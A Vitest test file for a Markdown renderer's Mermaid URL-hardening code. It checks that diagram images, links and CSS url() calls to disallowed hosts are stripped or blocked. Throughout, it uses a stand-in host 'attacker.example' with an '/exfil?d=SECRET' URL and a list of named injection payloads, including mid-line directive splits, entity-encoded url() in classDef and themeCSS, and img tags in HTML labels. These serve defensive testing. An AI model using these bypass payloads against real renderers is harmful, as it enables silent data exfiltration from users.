import { createMermaidPlugin } from "@streamdown/mermaid";
import { render, waitFor } from "@testing-library/react";
import { harden } from "rehype-harden";
import { beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { defaultRehypePlugins, Streamdown } from "../index";
import type { UrlTransform } from "../lib/markdown";
import { createUrlResolver, getUrlPolicy } from "../lib/mermaid/harden";
import { renderMermaidSvg } from "../lib/mermaid/render";
import { sanitizeMermaidSource } from "../lib/mermaid/sanitize-source";
import { sanitizeMermaidSvg } from "../lib/mermaid/sanitize-svg";
import type { DiagramPlugin } from "../lib/plugin-types";
import {
  installMermaidDomPolyfills,
  trackInsertedUrls,
} from "./mermaid-test-utils";

const ATTACKER = "https://attacker.example";
const REMOTE_IMAGE = `${ATTACKER}/image.png`;
const SECRET = `${ATTACKER}/exfil?d=SECRET`;
const CDN_IMAGE = "https://cdn.example.com/chart.png";
const TIMEOUT = 30_000;

const restricted = {
  allowedImagePrefixes: ["https://cdn.example.com/"],
  allowedLinkPrefixes: ["https://docs.example.com/"],
  defaultOrigin: "https://app.example.com",
};
const pluginsWith = (options: object) => [
  defaultRehypePlugins.raw,
  defaultRehypePlugins.sanitize,
  [harden, options],
];
const resolver = createUrlResolver({ hardenOptions: [restricted] });

/** Whether any attribute or stylesheet in the tree references the attacker. */
const referencesAttacker = (root: ParentNode) =>
  Array.from(root.querySelectorAll("*")).some(
    (element) =>
      Array.from(element.attributes).some(
        (attribute) =>
          ["href", "xlink:href", "src", "style"].includes(attribute.name) &&
          attribute.value.includes("attacker.example")
      ) ||
      (element.localName === "style" &&
        (element.textContent ?? "").includes("attacker.example"))
  );

describe("getUrlPolicy", () => {
  it("is off for the default (allow-all) harden entry", () => {
    expect(getUrlPolicy(Object.values(defaultRehypePlugins))).toBeUndefined();
    expect(getUrlPolicy(undefined)).toBeUndefined();
  });

  it("is on when a harden entry restricts URLs", () => {
    expect(getUrlPolicy(pluginsWith(restricted) as never)).toEqual({
      hardenOptions: [restricted],
    });
  });

  it("ignores disabled entries", () => {
    expect(getUrlPolicy([[harden, false]] as never)).toBeUndefined();
  });
});

describe("Mermaid urlTransform", () => {
  it.each([
    null,
    undefined,
    "",
  ])("blocks callback result %j before render and in SVG", async (result) => {
    const urlTransform = vi.fn(() => result);
    const policy = getUrlPolicy(
      Object.values(defaultRehypePlugins),
      urlTransform
    );
    expect(policy).toBeDefined();
    const renderSvg = vi.fn().mockResolvedValue({
      svg: `<svg><image href="${REMOTE_IMAGE}"/><a href="${REMOTE_IMAGE}"><text>Open</text></a></svg>`,
    });
    const plugin: DiagramPlugin = {
      name: "mermaid",
      type: "diagram",
      language: "mermaid",
      getMermaid: () => ({ initialize: vi.fn(), render: renderSvg }),
    };
    const svg = await renderMermaidSvg({
      chart: `flowchart TD\nA@{ img: "${REMOTE_IMAGE}" }`,
      plugin,
      urlPolicy: policy,
    });
    expect(renderSvg).toHaveBeenCalledWith(
      expect.any(String),
      "flowchart TD\nA"
    );
    expect(svg).not.toContain(ATTACKER);
    expect(svg).toContain("Open");
    expect(urlTransform).toHaveBeenCalledWith(
      REMOTE_IMAGE,
      "src",
      expect.objectContaining({ tagName: "img" })
    );
    expect(urlTransform).toHaveBeenCalledWith(
      REMOTE_IMAGE,
      "href",
      expect.objectContaining({ tagName: "a" })
    );
  });

  it("proxies images before render without proxying the result a second time", () => {
    const urlTransform = vi.fn(
      (url: string) => `/proxy?url=${encodeURIComponent(url)}`
    );
    const policy = getUrlPolicy(undefined, urlTransform);
    expect(policy).toBeDefined();
    const resolve = createUrlResolver(policy ?? { hardenOptions: [] });
    const proxy = `/proxy?url=${encodeURIComponent(REMOTE_IMAGE)}`;
    expect(sanitizeMermaidSource(`A@{ img: "${REMOTE_IMAGE}" }`, resolve)).toBe(
      `A@{ img: "${proxy}" }`
    );
    expect(
      sanitizeMermaidSvg(`<svg><image href="${proxy}"/></svg>`, resolve)
    ).toContain(`href="${proxy}"`);
    expect(urlTransform).toHaveBeenCalledTimes(1);
  });

  it("applies harden restrictions before the callback, as Markdown does", () => {
    const urlTransform = vi.fn((url: string) => url);
    const policy = getUrlPolicy(pluginsWith(restricted) as never, urlTransform);
    const resolve = createUrlResolver(policy ?? { hardenOptions: [] });
    expect(resolve.image(REMOTE_IMAGE)).toBeNull();
    expect(urlTransform).not.toHaveBeenCalled();
    expect(resolve.image(CDN_IMAGE)).toBe(CDN_IMAGE);
    expect(urlTransform).toHaveBeenCalledOnce();
  });
});

describe("sanitizeMermaidSource", () => {
  const clean = (source: string) => sanitizeMermaidSource(source, resolver);

  it("drops shape metadata with a disallowed image", () => {
    expect(clean(`flowchart LR\n  A@{ img: "${SECRET}", label: "x" }`)).toBe(
      "flowchart LR\n  A"
    );
    expect(clean(`flowchart LR\n  A@{\n  img: '${SECRET}'\n  }`)).toBe(
      "flowchart LR\n  A"
    );
    expect(clean("flowchart LR\n  A@{ img: //attacker.example/p }")).toBe(
      "flowchart LR\n  A"
    );
  });

  it("keeps allowed images, resolving relative URLs against defaultOrigin", () => {
    expect(clean(`A@{ img: "${CDN_IMAGE}", h: 60 }`)).toBe(
      `A@{ img: "${CDN_IMAGE}", h: 60 }`
    );
    expect(clean(`A@{ img: ${CDN_IMAGE} }`)).toBe(`A@{ img: "${CDN_IMAGE}" }`);
    const cdnWithImgPath = "https://cdn.example.com/img/chart.png";
    expect(clean(`A@{ img: "${cdnWithImgPath}", h: 60 }`)).toBe(
      `A@{ img: "${cdnWithImgPath}", h: 60 }`
    );
    const sameOrigin = createUrlResolver({
      hardenOptions: [
        { ...restricted, allowedImagePrefixes: ["https://app.example.com"] },
      ],
    });
    expect(sanitizeMermaidSource('A@{ img: "/logo.png" }', sameOrigin)).toBe(
      'A@{ img: "/logo.png" }'
    );
    expect(clean('A@{ img: "/logo.png" }')).toBe("A");
  });

  it.each([
    4000, 16_000, 64_000,
  ])("checks plain image scalars containing %i spaces without suffix rescans", (count) => {
    for (const space of [" ", "\t"]) {
      const url = `${CDN_IMAGE}${space.repeat(count)}suffix`;
      const image = vi.fn((value: string) => value);
      const start = performance.now();
      const sanitized = sanitizeMermaidSource(`A@{ img: ${url} }`, {
        image,
        link: resolver.link,
      });
      expect(performance.now() - start).toBeLessThan(1000);
      expect(image).toHaveBeenCalledExactlyOnceWith(url);
      expect(sanitized).toBe(`A@{ img: ${JSON.stringify(url)} }`);
      // The same input still goes through the real URL policy and is blocked.
      expect(clean(`A@{ img: ${SECRET}${space.repeat(count)}suffix }`)).toBe(
        "A"
      );
    }
  });

  it.each([
    ", h: 60",
    "\nlabel: x",
    " # comment",
    "",
  ])("preserves the boundary after a plain image scalar: %j", (boundary) => {
    expect(clean(`A@{ img: ${CDN_IMAGE}  ${boundary}}`)).toBe(
      `A@{ img: "${CDN_IMAGE}"  ${boundary}}`
    );
  });

  it("checks quoted keys, quoted values, and every duplicate image entry", () => {
    expect(clean(`A@{ 'img': '${CDN_IMAGE}', "img": "${CDN_IMAGE}" }`)).toBe(
      `A@{ img: "${CDN_IMAGE}", img: "${CDN_IMAGE}" }`
    );
    expect(clean(`A@{ img: ${CDN_IMAGE}, img: ${SECRET} }`)).toBe("A");
    expect(clean(`A@{ img: "${CDN_IMAGE}" extra }`)).toBe("A");
    expect(clean("A@{ img: 'unterminated }")).toBe("A");
    expect(clean('A@{ img: "" }')).toBe("A");
    expect(clean("A@{ img: , h: 60 }")).toBe("A");
  });

  it("fails closed on YAML it cannot read with certainty", () => {
    expect(clean(`A@{ label: &u "${SECRET}", img: *u }`)).toBe("A");
    expect(clean(`A@{ "i\\x6dg": "${SECRET}" }`)).toBe("A");
    expect(clean(`A@{ x: &a "i\\x6dg"\n*a : "${SECRET}" }`)).toBe("A");
    expect(clean(`A@{ ?\n  "i\\\nmg"\n: "${SECRET}" }`)).toBe("A");
    expect(clean(`A@{ ? "i\\x6dg" # c\n: "${SECRET}" }`)).toBe("A");
    expect(clean(`A@{ label: "img", img: "${CDN_IMAGE}" }`)).toBe("A");
  });

  it("strips mid-line directives before checking shapes and CSS while keeping standalone directives", () => {
    expect(clean(`A@%%{init:{}}%%{ img: "${SECRET}" }`)).toBe("A");
    expect(clean(`A@{ i%%{init:{}}%%mg: "${SECRET}" }`)).toBe("A");
    expect(clean(`A@{ i%%%${"{init:{}}%%"}%{init:{}}%%mg: "${SECRET}" }`)).toBe(
      "A"
    );
    expect(clean(`classDef x fill:u%%{init:{}}%%rl(${SECRET})`)).toBe("");
    expect(clean(`classDef x fill:url#40;${SECRET}#41;`)).toBe("");
    const safeStandalone =
      '%%{init: {"theme": "dark", "themeCSS": ".node rect { fill: #fff; }"}}%%\nflowchart LR\n  A[hi]';
    expect(clean(safeStandalone)).toBe(safeStandalone);
  });

  it("keeps a standalone directive after a dropped mid-line directive", () => {
    expect(
      clean(
        'A %%{init: {"a": "b"}}%%\n%%{init: {"theme": "dark"}}%%\nflowchart LR'
      )
    ).toBe('A \n%%{init: {"theme": "dark"}}%%\nflowchart LR');
    expect(clean('A %%{init: {"theme": "dark"}')).toBe("A ");
    expect(clean("%%{init:{}}%%%%{init:{}}%%\nflowchart LR")).toBe(
      "%%{init:{}}%%\nflowchart LR"
    );
  });

  it.each([
    [`x${"%%".repeat(8000)}${"{}%%".repeat(8000)}`, "x"],
    [`x${"%".repeat(8000)}${"%{}%%".repeat(8000)}`, "x"],
    [`x${"%%{".repeat(5000)}${"}%%".repeat(5000)}`, `x${"}%%".repeat(4999)}`],
  ])("strips nested mid-line directives in one pass (%#)", (source, expected) => {
    const start = performance.now();
    const sanitized = clean(source);
    expect(performance.now() - start).toBeLessThan(1000);
    expect(sanitized).toBe(expected);
  });

  it("keeps hex colors before semicolons but drops Mermaid entities", () => {
    for (const statement of [
      "style A fill:#fff;",
      "style A fill:#111;",
      "classDef c fill:#f9f;stroke:#333;",
      "classDef c fill:#f9f,stroke:#333;",
      "style A fill:#112233;",
      "style A fill:#00000080;",
    ]) {
      expect(clean(`flowchart LR\n  ${statement}`)).toBe(
        `flowchart LR\n  ${statement}`
      );
    }
    for (const statement of [
      `classDef x fill:url#40;${SECRET}#41;`,
      `classDef x fill:#117;rl(${SECRET});`,
      `classDef x fill:url#lpar;${SECRET}#rpar;`,
      `classDef x fill:url#0040;${SECRET}#41;`,
      `linkStyle 0 stroke:url#40;${SECRET}#41;`,
      `classDef x fill:url\uFB02\u00B0\u00B040\u00B6\u00DF${SECRET})`,
    ]) {
      expect(clean(`flowchart LR\n  ${statement}`)).toBe("flowchart LR\n");
    }
    expect(
      clean(
        `%%{init: {"themeCSS": "a{b:url\uFB02\u00B0\u00B040\u00B6\u00DF${SECRET})}"}}%%\nflowchart LR`
      )
    ).toBe("\nflowchart LR");
  });

  it("leaves other metadata and unfinished blocks alone", () => {
    expect(clean('A@{ shape: rounded, label: "Visit a\\nb" }')).toBe(
      'A@{ shape: rounded, label: "Visit a\\nb" }'
    );
    expect(clean(`A@{ img: "${SECRET}`)).toBe(`A@{ img: "${SECRET}`);
    expect(clean(`A@{ img: "${SECRET}"\nB@{ img: "${SECRET}" }`)).toBe("A");
  });

  it("recovers a later image block after an unmatched quote", () => {
    const prefix = 'A@{ label: "unfinished\nB';
    expect(clean(`${prefix}@{ img: "${SECRET}" }`)).toBe(prefix);
    expect(clean(`${prefix}@{ img: "${CDN_IMAGE}" }`)).toBe(
      `${prefix}@{ img: "${CDN_IMAGE}" }`
    );
  });

  it("ignores braces inside quoted metadata and quotes before openers", () => {
    expect(clean(`"label" A@{ label: "}", img: "${SECRET}" }`)).toBe(
      '"label" A'
    );
    expect(clean(`" A@{ img: "${SECRET}" } B@{ shape: rect }`)).toBe(
      '" A B@{ shape: rect }'
    );
  });

  it.each([
    4000, 16_000, 64_000,
  ])("handles %i unfinished metadata openers without suffix rescans", (count) => {
    // A generous absolute budget avoids timing-ratio noise on fast runs.
    // The old full-suffix retry takes seconds at the larger sizes.
    for (const opener of ["@{", '@{ "']) {
      const source = `flowchart LR\n${opener.repeat(count)}`;
      const start = performance.now();
      const sanitized = clean(source);
      expect(performance.now() - start).toBeLessThan(1000);
      expect(sanitized).toBe(source);
    }
  });

  it("handles nested unterminated tags without reparsing them", () => {
    const source = `flowchart LR\nA["${"<img ".repeat(64_000)}"]`;
    const start = performance.now();
    const sanitized = clean(source);
    expect(performance.now() - start).toBeLessThan(1000);
    expect(sanitized).toBe(source);
  });

  it.each([
    4000, 16_000, 64_000,
  ])("handles %i blank lines and line separators without rescans", (count) => {
    for (const line of ["\n", "\n  \t", "\u2028", "\u2029", "\u2028 "]) {
      const source = `flowchart LR${line.repeat(count)}A`;
      const start = performance.now();
      const sanitized = clean(source);
      expect(performance.now() - start).toBeLessThan(1000);
      expect(sanitized).toBe(source);
    }
  });

  it("strips comment lines after blank lines and line separators", () => {
    expect(clean("flowchart LR\n%% comment\n  A")).toBe("flowchart LR\n  A");
    expect(clean("flowchart LR\n  \t%% comment\n  A")).toBe(
      "flowchart LR\n  A"
    );
    expect(clean("flowchart LR\n\n\n  %% comment\n  A")).toBe(
      "flowchart LR\n\n\n  A"
    );
    expect(clean("flowchart LR\u2028%% comment\n  A")).toBe(
      "flowchart LR\u2028  A"
    );
    expect(clean("flowchart LR\u2029 %% comment\n  A")).toBe(
      "flowchart LR\u2029  A"
    );
    expect(
      clean(`flowchart LR\n\n  %% "{ unmatched\n  A@{ img: "${SECRET}" }`)
    ).toBe("flowchart LR\n\n  A");
    expect(clean(`flowchart LR\u2028%% '{\n  A@{ img: "${SECRET}" }`)).toBe(
      "flowchart LR\u2028  A"
    );
    const directive = '\n\n  %%{init: {"theme": "dark"}}%%\nflowchart LR';
    expect(clean(directive)).toBe(directive);
  });

  it("drops unsafe style statements after line separators and semicolons", () => {
    for (const [separator, kept] of [
      ["\u2028", "\u2028"],
      ["\u2029", "\u2029"],
      ["\u2028 ", "\u2028"],
      [";", ";"],
      ["; ", ";"],
    ]) {
      for (const statement of [
        "style A fill:url(//a.example/z)",
        `classDef x fill:url#40;${SECRET}#41;`,
        `linkStyle 0 stroke:url(${SECRET})`,
      ]) {
        expect(clean(`flowchart LR${separator}${statement}`)).toBe(
          `flowchart LR${kept}`
        );
      }
    }
  });

  it("drops config and style statements that could request a URL", () => {
    expect(
      clean(
        `%%{init: {"themeCSS": "body{background:url(${SECRET})}"}}%%\nflowchart LR\n  A`
      )
    ).toBe("\nflowchart LR\n  A");
    expect(
      clean('---\nconfig:\n  themeCSS: "u\\72l(x)"\n---\nflowchart LR\n  A')
    ).toBe("flowchart LR\n  A");
    expect(clean("flowchart LR\n  classDef c fill:url(//a.example/z)")).toBe(
      "flowchart LR\n"
    );
    expect(clean("flowchart LR\n  classDef c fill:#f9f,stroke:#333")).toBe(
      "flowchart LR\n  classDef c fill:#f9f,stroke:#333"
    );
  });
});

describe("Mermaid source work limit", () => {
  const mockPlugin = () => {
    const renderSvg = vi.fn().mockResolvedValue({ svg: "" });
    const plugin: DiagramPlugin = {
      name: "mermaid",
      type: "diagram",
      language: "mermaid",
      getMermaid: vi.fn(() => ({ initialize: vi.fn(), render: renderSvg })),
    };
    return { plugin, renderSvg };
  };

  it("rejects oversized restricted diagrams before source processing or plugin initialization", async () => {
    const { plugin } = mockPlugin();
    // A larger Mermaid configuration must not bypass the hardening work limit.
    await expect(
      renderMermaidSvg({
        chart: `A@{ img: ${SECRET}${" ".repeat(50_001)}suffix }`,
        config: { maxTextSize: 100_000 },
        plugin,
        urlPolicy: { hardenOptions: [restricted] },
      })
    ).rejects.toThrow("URL-hardening limit");
    expect(plugin.getMermaid).not.toHaveBeenCalled();
  });

  it.each([
    50_000, 50_001,
  ])("does not limit unrestricted diagrams of %i characters", async (length) => {
    const { plugin, renderSvg } = mockPlugin();
    const chart = "x".repeat(length);
    await renderMermaidSvg({ chart, plugin });
    expect(renderSvg).toHaveBeenCalledWith(expect.any(String), chart);
  });

  it("accepts restricted diagrams at the work limit", async () => {
    const { plugin, renderSvg } = mockPlugin();
    const chart = "x".repeat(50_000);
    await renderMermaidSvg({
      chart,
      plugin,
      urlPolicy: { hardenOptions: [restricted] },
    });
    expect(renderSvg).toHaveBeenCalledWith(expect.any(String), chart);
  });

  it("forces nested htmlLabels options to false when hardening is active", async () => {
    const { plugin } = mockPlugin();
    await renderMermaidSvg({
      chart: "flowchart LR\n  A[hi]",
      config: {
        htmlLabels: true,
        flowchart: { htmlLabels: true, curve: "basis" },
        class: { htmlLabels: true },
      },
      plugin,
      urlPolicy: { hardenOptions: [restricted] },
    });
    expect(plugin.getMermaid).toHaveBeenCalledWith(
      expect.objectContaining({
        htmlLabels: false,
        flowchart: { htmlLabels: false, curve: "basis" },
        class: { htmlLabels: false },
      })
    );
  });
});

describe("sanitizeMermaidSvg", () => {
  const clean = (svg: string) => {
    const document = new DOMParser().parseFromString(
      sanitizeMermaidSvg(svg, resolver),
      "text/html"
    );
    return document.body;
  };

  it("removes disallowed images and keeps allowed ones", () => {
    const body = clean(
      `<svg><image href="${SECRET}"/><image xlink:href="${SECRET}"/><image href="${CDN_IMAGE}"/><foreignObject><img src="${SECRET}"></foreignObject></svg>`
    );
    expect(referencesAttacker(body)).toBe(false);
    expect(body.querySelectorAll("image")).toHaveLength(1);
    expect(body.querySelector("img")).toBeNull();
  });

  it("unwraps disallowed links and keeps allowed and local ones", () => {
    const body = clean(
      `<svg><a href="${SECRET}"><text>Open</text></a><a href="https://docs.example.com/x"><text>Docs</text></a><use href="#marker"/></svg>`
    );
    expect(referencesAttacker(body)).toBe(false);
    expect(body.textContent).toContain("Open");
    expect(body.querySelectorAll("a")).toHaveLength(1);
    expect(body.querySelector("use")?.getAttribute("href")).toBe("#marker");
  });

  it("removes CSS that requests a URL but keeps local references", () => {
    const body = clean(
      `<svg><style>.a{background:url(${SECRET})}</style><path style="fill:url(${SECRET})" marker-end="url(#arrow)"/></svg>`
    );
    expect(referencesAttacker(body)).toBe(false);
    expect(body.querySelector("path")?.getAttribute("marker-end")).toBe(
      "url(#arrow)"
    );
  });
});

describe("Mermaid rendering with a restrictive harden config", () => {
  const MERMAID_SVG = '[role="img"] > svg[aria-roledescription]';
  let tracker: ReturnType<typeof trackInsertedUrls>;

  beforeAll(() => {
    installMermaidDomPolyfills();
  });

  beforeEach(() => {
    tracker = trackInsertedUrls();
    return () => tracker.stop();
  });

  const renderDiagram = async (
    chart: string,
    options: {
      rehypePlugins?: unknown[];
      unsafe?: boolean;
      urlTransform?: UrlTransform;
    } = {}
  ) => {
    const view = render(
      <Streamdown
        mermaid={options.unsafe ? { unsecureRawMermaidRender: true } : {}}
        mode="static"
        plugins={{ mermaid: createMermaidPlugin() }}
        rehypePlugins={
          (options.rehypePlugins ?? pluginsWith(restricted)) as never
        }
        urlTransform={options.urlTransform}
      >
        {`\`\`\`mermaid\n${chart}\n\`\`\``}
      </Streamdown>
    );
    await waitFor(
      () => expect(view.container.querySelector(MERMAID_SVG)).not.toBeNull(),
      { timeout: TIMEOUT }
    );
    return view;
  };

  it(
    "blocks image requests with urlTransform alone and default plugins",
    async () => {
      const { container } = await renderDiagram(
        `flowchart TD\nA@{ img: "${REMOTE_IMAGE}", label: "Chart", h: 60 }\nA --> B`,
        {
          rehypePlugins: Object.values(defaultRehypePlugins),
          urlTransform: () => null,
        }
      );
      expect(referencesAttacker(container)).toBe(false);
      expect(tracker.read()).not.toContain("attacker.example");
    },
    TIMEOUT
  );

  it(
    "rerenders an existing diagram when only the callback changes",
    async () => {
      const plugin = createMermaidPlugin();
      const children = `\`\`\`mermaid\nflowchart TD\nA@{ img: "${CDN_IMAGE}", label: "Chart", h: 60 }\n\`\`\``;
      const view = render(
        <Streamdown
          mode="static"
          plugins={{ mermaid: plugin }}
          urlTransform={(url) => url}
        >
          {children}
        </Streamdown>
      );
      await waitFor(
        () => expect(view.container.querySelector("image")).not.toBeNull(),
        { timeout: TIMEOUT }
      );
      view.rerender(
        <Streamdown
          mode="static"
          plugins={{ mermaid: plugin }}
          urlTransform={() => null}
        >
          {children}
        </Streamdown>
      );
      await waitFor(
        () => {
          expect(view.container.querySelector(MERMAID_SVG)).not.toBeNull();
          expect(view.container.querySelector("image")).toBeNull();
        },
        { timeout: TIMEOUT }
      );
    },
    TIMEOUT
  );

  const attacks = {
    "an image in an HTML label": `flowchart TD\n  A["<img src='${SECRET}'>"] --> B[Done]`,
    "HTML labels re-enabled by a directive": `%%{init: {"htmlLabels": true, "flowchart": {"htmlLabels": true}}}%%\nflowchart TD\n  A["<img src='${SECRET}'>"] --> B[Done]`,
    "HTML labels re-enabled by frontmatter": `---\nconfig:\n  htmlLabels: true\n---\nflowchart TD\n  A["<img src='${SECRET}'>"] --> B[Done]`,
    "an image shape": `flowchart TD\n  A@{ img: "${SECRET}", label: "Chart", h: 60 }\n  A --> B[Done]`,
    "an image shape split by a mid-line directive": `flowchart TD\n  A@%%{init:{}}%%{ img: "${SECRET}", label: "Chart", h: 60 }\n  A --> B[Done]`,
    "an img key split by a mid-line directive": `flowchart TD\n  A@{ i%%{init:{}}%%mg: "${SECRET}", label: "Chart", h: 60 }\n  A --> B[Done]`,
    "a classDef URL using Mermaid #40; entities": `flowchart TD\n  classDef x background:url#40;${SECRET}#41;\n  A[Node]:::x --> B[Done]`,
    "themeCSS from a directive": `%%{init: {"themeCSS": "body{background:url(${SECRET})}"}}%%\nflowchart TD\n  A --> B[Done]`,
    "a link in an HTML label": `flowchart TD\n  A["<a href='${SECRET}'>Open</a>"] --> B[Done]`,
  };

  for (const [name, chart] of Object.entries(attacks)) {
    it(
      `never requests or renders ${name}`,
      async () => {
        const { container } = await renderDiagram(chart);
        expect(referencesAttacker(container)).toBe(false);
        expect(tracker.read()).not.toContain("attacker.example");
      },
      TIMEOUT
    );
  }

  it(
    "removes a disallowed click link from the displayed diagram",
    async () => {
      const { container } = await renderDiagram(
        `flowchart TD\n  A[Open] --> B[Done]\n  click A href "${SECRET}"`
      );
      expect(referencesAttacker(container)).toBe(false);
      expect(container.textContent).toContain("Open");
    },
    TIMEOUT
  );

  it(
    "renders an allowed image",
    async () => {
      const { container } = await renderDiagram(
        `flowchart TD\n  A@{ img: "${CDN_IMAGE}", label: "Chart", h: 60 }`
      );
      expect(container.querySelector("image")?.getAttribute("href")).toBe(
        CDN_IMAGE
      );
    },
    TIMEOUT
  );

  it(
    "keeps HTML labels with the default (allow-all) plugins",
    async () => {
      const { container } = await renderDiagram("flowchart TD\n  A --> B", {
        rehypePlugins: Object.values(defaultRehypePlugins),
      });
      expect(container.querySelector("foreignObject")).not.toBeNull();
    },
    TIMEOUT
  );

  it(
    "renders the raw Mermaid result with unsecureRawMermaidRender",
    async () => {
      const { container } = await renderDiagram(
        `flowchart TD\n  A["<img src='${SECRET}'>"] --> B[Done]`,
        { unsafe: true }
      );
      expect(container.querySelector("foreignObject")).not.toBeNull();
      expect(tracker.read()).toContain("attacker.example");
    },
    TIMEOUT
  );
});
